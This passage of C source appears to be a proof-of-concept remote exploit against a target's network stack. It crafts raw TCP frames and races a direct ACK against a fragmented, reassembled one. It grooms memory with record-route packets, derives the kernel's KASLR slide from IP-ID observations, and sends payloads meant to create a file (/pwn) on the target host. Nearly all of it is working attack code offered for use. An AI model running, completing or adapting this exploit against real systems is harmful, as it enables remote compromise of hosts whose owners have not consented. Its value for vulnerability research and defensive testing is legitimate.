};

static void create_anchors(int txfd, int rxfd, const uint8_t source_mac[6],
			   const uint8_t next_hop_mac[6], uint32_t sip,
			   uint32_t target_ip, uint16_t dport, unsigned int i,
			   unsigned int local_flow, const uint8_t mss_option[4],
			   struct anchor_state anchors[ANCHOR_COUNT])
{
	struct frame syn;

	for (unsigned int j = 0; j < ANCHOR_COUNT; j++) {
		bool got_synack = false;

		anchors[j].sport = (uint16_t)(1024U + local_flow * 16U + j);
		anchors[j].seq = 0x6a000000U + i * 17U + j;
		build_tcp_frame(&syn, source_mac, next_hop_mac, sip, target_ip,
				anchors[j].sport, dport, anchors[j].seq, 0,
				TCP_SYN, (uint16_t)(0x2000U + i * 16U + j),
				true, mss_option, 4);
		for (int retry = 0; retry < 3 && !got_synack; retry++) {
			drain_rx(rxfd);
			send_frame(txfd, &syn);
			got_synack = wait_synack(rxfd, target_ip, sip,
						 anchors[j].sport, dport,
						 anchors[j].seq,
						 &anchors[j].server_isn);
		}
		if (!got_synack) {
			ui_fail(EXIT_FAILURE,
				"anchor %u/%u SYN-ACK timeout at attempt %u", j,
				ANCHOR_COUNT, i);
		}
	}
}

static void release_anchors(int txfd, const uint8_t source_mac[6],
			    const uint8_t next_hop_mac[6], uint32_t sip,
			    uint32_t target_ip, uint16_t dport, unsigned int i,
			    const struct anchor_state anchors[ANCHOR_COUNT])
{
	struct frame rst;

	for (unsigned int k = 0; k < ANCHOR_COUNT; k++) {
		unsigned int j = (k & 1U) ? (k / 2U) :
					    (ANCHOR_COUNT - 1U - k / 2U);
		build_tcp_frame(&rst, source_mac, next_hop_mac, sip, target_ip,
				anchors[j].sport, dport, anchors[j].seq + 1,
				anchors[j].server_isn + 1, TCP_RST | TCP_ACK,
				(uint16_t)(0x3000U + i * 16U + j), false, NULL,
				0);
		send_frame(txfd, &rst);
		short_sleep_ns(10000L);
	}
	short_sleep_ns(50000L);
}

static void run_writer(const struct poc_config *config, uint32_t slide)
{
	static const uint8_t mss_option[4] = { 2, 4, 0x05, 0xb4 };
	static const uint8_t ack_nops[40] = { [0 ... 39] = 1 };
	uint8_t source_mac[ETH_ALEN], next_hop_mac[ETH_ALEN];
	uint32_t target_ip = config->target.s_addr;
	char target_text[INET_ADDRSTRLEN];
	int txfd, rxfd;
	struct race_worker workers[2] = { 0 };
	uint64_t races = 0, synacks = 0, timeouts = 0;
	uint64_t creator_bursts = 0;
	uint32_t rng = 0x5a17c92eU;

	memset(&writer, 0, sizeof(writer));
	atomic_init(&writer.race_epoch, 0);
	atomic_init(&writer.race_start_ns, 0);
	atomic_init(&writer.workers_ready, 0);
	atomic_init(&writer.workers_stop, false);
	set_creator_for_slide(slide);
	if (!inet_ntop(AF_INET, &config->target, target_text,
		       sizeof(target_text)))
		ui_fail_errno(EXIT_FAILURE, "target address format");

	resolve_source_link(config->interface, target_ip, source_mac,
			    next_hop_mac);
	txfd = packet_socket(config->interface, false);
	writer.tx_address.sll_family = AF_PACKET;
	writer.tx_address.sll_protocol = htons(ETH_P_IP);
	writer.tx_address.sll_ifindex = (int)config->ifindex;
	writer.tx_address.sll_halen = ETH_ALEN;
	memcpy(writer.tx_address.sll_addr, next_hop_mac, ETH_ALEN);

	trace_printf("[writer] interface=%s target=%s:%u attempts=%u\n",
		     config->interface, target_text, TARGET_PORT,
		     WRITER_ATTEMPTS);
	trace_printf(
		"[writer] source_mac=%02x:%02x:%02x:%02x:%02x:%02x next_hop_mac=%02x:%02x:%02x:%02x:%02x:%02x\n",
		source_mac[0], source_mac[1], source_mac[2], source_mac[3],
		source_mac[4], source_mac[5], next_hop_mac[0], next_hop_mac[1],
		next_hop_mac[2], next_hop_mac[3], next_hop_mac[4],
		next_hop_mac[5]);
	trace_printf("[writer] racing direct and reassembled final ACKs\n");
	fflush(stdout);

	rxfd = packet_socket(config->interface, true);
	{
		int rcvbuf = 4 * 1024 * 1024;
		(void)setsockopt(rxfd, SOL_SOCKET, SO_RCVBUF, &rcvbuf,
				 sizeof(rcvbuf));
	}
	drain_rx(rxfd);

	workers[0].fd = packet_socket(config->interface, false);
	workers[0].cpu = 0;
	workers[0].delay_ns =
		FRAGMENT_LEAD_NS > 0 ? (uint64_t)FRAGMENT_LEAD_NS : 0;
	workers[1].fd = packet_socket(config->interface, false);
	workers[1].cpu = 1;
	workers[1].delay_ns =
		FRAGMENT_LEAD_NS < 0 ? (uint64_t)-FRAGMENT_LEAD_NS : 0;
	for (int i = 0; i < 2; i++) {
		int rc;

		atomic_init(&workers[i].done, 0);
		rc = pthread_create(&workers[i].thread, NULL, race_worker_main,
				    &workers[i]);
		if (rc != 0) {
			ui_fail(EXIT_FAILURE,
				"could not start writer worker: %s",
				strerror(rc));
		}
	}
	while (atomic_load_explicit(&writer.workers_ready,
				    memory_order_acquire) != 2)
		sched_yield();

	for (unsigned int i = 0; i < WRITER_ATTEMPTS; i++) {
		struct frame syn, full_ack, frag_ack, first_frag, last_frag,
			rst, groom;
		struct anchor_state anchors[ANCHOR_COUNT];
		struct successor_state successors[SUCCESSOR_BATCH_COUNT];
		unsigned int local_flow = i % WRITER_FLOWS_PER_ALIAS;
		uint32_t sip = attempt_ip(config, i);
		uint16_t sport = (uint16_t)(20000U + local_flow);
		uint32_t syn_seq, server_isn;
		uint64_t epoch = (uint64_t)i + 1;

		if (local_flow == 0) {
			struct in_addr source = { .s_addr = sip };
			char source_text[INET_ADDRSTRLEN];

			if (!inet_ntop(AF_INET, &source, source_text,
				       sizeof(source_text)))
				ui_fail_errno(EXIT_FAILURE,
					      "writer source address format");
			trace_printf(
				"[writer] address group=%u first_attempt=%u "
				"source=%s flows=%u\n",
				i / WRITER_FLOWS_PER_ALIAS, i, source_text,
				WRITER_FLOWS_PER_ALIAS);
			fflush(stdout);
		}
		create_anchors(txfd, rxfd, source_mac, next_hop_mac, sip,
			       target_ip, TARGET_PORT, i, local_flow,
			       mss_option, anchors);
		rng = rng * 1664525U + 1013904223U;
		syn_seq = rng;
		build_tcp_frame(&syn, source_mac, next_hop_mac, sip, target_ip,
				sport, TARGET_PORT, syn_seq, 0, TCP_SYN,
				(uint16_t)(0x4000U + i), true, mss_option,
				sizeof(mss_option));
		unsigned int response_waits = 0;

		for (;;) {
			drain_rx(rxfd);
			send_frame(txfd, &syn);
			if (wait_synack(rxfd, target_ip, sip, sport,
					TARGET_PORT, syn_seq, &server_isn))
				break;
			timeouts++;
			if (++response_waits >= 10 && response_waits % 10 == 0)
				ui_spinner("Waiting for target SYN-ACK...",
					   response_waits / 10);
			if (timeouts <= 10)
				trace_printf(
					"[writer] attempt=%u SYN-ACK timeout; retrying\n",
					i);
			short_sleep_ns(1000000L);
		}
		synacks++;
		release_anchors(txfd, source_mac, next_hop_mac, sip, target_ip,
				TARGET_PORT, i, anchors);

		build_tcp_frame(&full_ack, source_mac, next_hop_mac, sip,
				target_ip, sport, TARGET_PORT, syn_seq + 1,
				server_isn + 1, TCP_ACK,
				(uint16_t)(0x8000U + i), true, ack_nops,
				sizeof(ack_nops));
		build_tcp_frame(&frag_ack, source_mac, next_hop_mac, sip,
				target_ip, sport, TARGET_PORT, syn_seq + 1,
				server_isn + 1, TCP_ACK,
				(uint16_t)(0x8000U + i), true, NULL, 0);
		build_ack_fragments(&frag_ack, (uint16_t)(0xc000U + i),
				    &first_frag, &last_frag);
		workers[0].frame = full_ack;
		workers[1].frame = last_frag;

		send_frame(txfd, &first_frag);
		short_sleep_ns(200000L);
		atomic_store_explicit(&writer.race_start_ns,
				      monotonic_ns() + 100000ULL,
				      memory_order_release);
		atomic_store_explicit(&writer.race_epoch, epoch,
				      memory_order_release);
		uint64_t done_deadline = monotonic_ns() + 2000000000ULL;

		while (atomic_load_explicit(&workers[0].done,
					    memory_order_acquire) != epoch ||
		       atomic_load_explicit(&workers[1].done,
					    memory_order_acquire) != epoch) {
			if (monotonic_ns() >= done_deadline) {
				ui_fail(EXIT_FAILURE,
					"worker send timeout at attempt %u", i);
			}
			sched_yield();
		}
		races++;
		if (GROOM_DELAY_NS > 0)
			short_sleep_ns(GROOM_DELAY_NS);
		for (int j = 0; j < 32; j++) {
			build_record_route_ack_frame(&groom, source_mac, next_hop_mac,
					     sip, target_ip,
					     (uint16_t)(62000U + j),
					     TARGET_PORT,
					     (uint16_t)(0x5000U + i + j), 128);
			send_frame(txfd, &groom);
		}

		establish_successor_batch(txfd, rxfd, source_mac, next_hop_mac,
					  sip, target_ip, TARGET_PORT, i,
					  successors);
		close_successor_batch(txfd, source_mac, next_hop_mac, sip,
				      target_ip, TARGET_PORT, i, successors);
		build_tcp_frame(&rst, source_mac, next_hop_mac, sip, target_ip,
				sport, TARGET_PORT, syn_seq + 1, server_isn + 1,
				TCP_RST | TCP_ACK, (uint16_t)(0xe000U + i),
				false, NULL, 0);
		send_frame(txfd, &rst);

		uint64_t reburst_begin = monotonic_ns();

		for (unsigned int burst = 0; burst < CREATOR_REBURST_COUNT;
		     burst++) {
			uint64_t requested_offset =
				(uint64_t)burst * CREATOR_REBURST_INTERVAL_NS;
			uint64_t elapsed = monotonic_ns() - reburst_begin;

			if (elapsed < requested_offset)
				short_sleep_ns(
					(long)(requested_offset - elapsed));
			uint64_t burst_begin = monotonic_ns();
			uint16_t creator_id_base =
				(uint16_t)(0x7000U +
					   i * (CREATOR_REBURST_COUNT *
						CREATOR_PACKETS_PER_BURST) +
					   burst * CREATOR_PACKETS_PER_BURST);

			for (unsigned int j = 0; j < CREATOR_PACKETS_PER_BURST;
			     j++) {
				build_record_route_ack_frame(
					&groom, source_mac, next_hop_mac, sip,
					target_ip, (uint16_t)(62000U + j),
					TARGET_PORT,
					(uint16_t)(creator_id_base + j), 128);
				set_record_route_creat_payload(&groom);
				send_frame(txfd, &groom);
			}
			trace_printf(
				"[writer] creator burst attempt=%u index=%u/%u planned_ns=%llu actual_ns=%llu packets=%u first_id=%u\n",
				i, burst + 1, CREATOR_REBURST_COUNT,
				(unsigned long long)requested_offset,
				(unsigned long long)(burst_begin -
						     reburst_begin),
				CREATOR_PACKETS_PER_BURST, creator_id_base);
			fflush(stdout);
			creator_bursts++;
		}
		uint64_t elapsed = monotonic_ns() - reburst_begin;

		if (elapsed < CREATOR_FLOW_DWELL_NS)
			short_sleep_ns((long)(CREATOR_FLOW_DWELL_NS - elapsed));
		trace_printf(
			"[writer] creator dwell attempt=%u planned_ns=%u actual_ns=%llu bursts=%u packets_per_burst=%u\n",
			i, CREATOR_FLOW_DWELL_NS,
			(unsigned long long)(monotonic_ns() - reburst_begin),
			CREATOR_REBURST_COUNT, CREATOR_PACKETS_PER_BURST);
		fflush(stdout);

		if ((races % 100U) == 0) {
			trace_printf(
				"[writer] attempts=%llu synacks=%llu timeouts=%llu\n",
				(unsigned long long)races,
				(unsigned long long)synacks,
				(unsigned long long)timeouts);
			fflush(stdout);
		}
		ui_progress("Sending write attempts", i + 1, WRITER_ATTEMPTS,
			    "attempts");
	}

	char attempts_text[32];

	ui_format_count(WRITER_ATTEMPTS, attempts_text);
	ui_line("✓ Write attempts sent | %s/%s", attempts_text, attempts_text);
	ui_set_stage(5);
	ui_progress("Maintaining payload", 0,
		    CREATOR_MAINTENANCE_NS / UINT64_C(1000000000), "seconds");

	run_creator_maintenance(txfd, source_mac, next_hop_mac,
				attempt_ip(config, WRITER_ATTEMPTS - 1U),
				target_ip, TARGET_PORT);
	ui_progress("Maintaining payload",
		    CREATOR_MAINTENANCE_NS / UINT64_C(1000000000),
		    CREATOR_MAINTENANCE_NS / UINT64_C(1000000000), "seconds");
	ui_line("✓ Follow-up payload maintenance complete");

	atomic_store_explicit(&writer.workers_stop, true, memory_order_release);
	for (int i = 0; i < 2; i++)
		(void)pthread_join(workers[i].thread, NULL);

	trace_printf(
		"[writer] complete attempts=%llu synacks=%llu timeouts=%llu creator_bursts=%llu\n",
		(unsigned long long)races, (unsigned long long)synacks,
		(unsigned long long)timeouts,
		(unsigned long long)creator_bursts);
}
static int validate_alias_map(void)
{
	for (unsigned int round = 0; round < ROUNDS; round++) {
		bool seen[254] = { false };

		for (unsigned int position = 0; position < ALIASES;
		     position++) {
			uint8_t octet = permutations[round][position];

			if (octet < 3 || octet > 253 || seen[octet])
				return 2;
			seen[octet] = true;
		}
	}
	if (group_of(SAMPLE_COUNT - 1) != BUCKET_COUNT - 1 ||
	    group_end(BUCKET_COUNT - 1) != SAMPLE_COUNT)
		return 2;
	return 0;
}

static int run_poc(const struct poc_config *config)
{
	uint32_t slide = 0;

	init_permutations();
	if (validate_alias_map() != 0)
		ui_fail(2, "internal alias map validation failed");
	struct solver_input input;

	ui_set_stage(2);
	ui_progress("Collecting IP-ID", 0, WAVES * SAMPLE_COUNT, "probes");
	if (collect_ipid_pairs(config, &input) != 0)
		ui_fail(3, "usable IP-ID pairs: %u (minimum: %u)", input.count,
			MIN_PAIRS);
	ui_line("✓ IP-ID observations ready | usable IP-ID pairs: %u",
		input.count);

	ui_set_stage(3);
	ui_progress("Calculating slide", 0, 512, "slides checked");
	solve_slide_parallel(config, &input, &slide);
	ui_line("✓ KASLR slide determined | 0x%08x", slide);
	ui_set_stage(4);
	ui_progress("Sending write attempts", 0, WRITER_ATTEMPTS, "attempts");
	run_writer(config, slide);
	ui_set_stage(6);
	ui_line("✓ PoC transmission finished | exit status: 0");
	ui_line("Target file             Unverified from source");
	ui_line("Check on target         ls -al /pwn");
	return 0;
}

static void parse_config(int argc, char **argv, struct poc_config *config)
{
	uint32_t network;

	if (argc != 4)
		ui_fail(2, "usage: %s IFACE OWNED_24_NETWORK TARGET_IP",
			argv[0]);
	memset(config, 0, sizeof(*config));
	if (strlen(argv[1]) == 0 || strlen(argv[1]) >= IFNAMSIZ)
		ui_fail(2, "invalid source interface");
	memcpy(config->interface, argv[1], strlen(argv[1]) + 1);
	config->ifindex = if_nametoindex(config->interface);
	if (config->ifindex == 0)
		ui_fail_errno(2, "source interface lookup");
	if (inet_pton(AF_INET, argv[2], &config->owned_network) != 1)
		ui_fail(2, "owned network must be an IPv4 network address");
	network = ntohl(config->owned_network.s_addr);
	if ((network & UINT32_C(0xff)) != 0)
		ui_fail(2, "owned network must have zero /24 host bits");
	if (inet_pton(AF_INET, argv[3], &config->target) != 1)
		ui_fail(2, "target must be an IPv4 address");
}

int main(int argc, char **argv)
{
	struct poc_config config;

	ui_init();
	ui_banner();
	ui_set_stage(1);
	parse_config(argc, argv, &config);
	ui_line("Target                 %s:%u", argv[3], TARGET_PORT);
	ui_line("Source                 %s | %s/24", argv[1], argv[2]);
	ui_line("Requested file         /%s", CREATED_FILE_NAME);
	ui_spinner("Checking route and next hop...", 0);
	resolve_source_link(config.interface, config.target.s_addr,
			    config.source_mac, config.next_hop_mac);
	ui_line("✓ Network ready");
	return run_poc(&config);
}
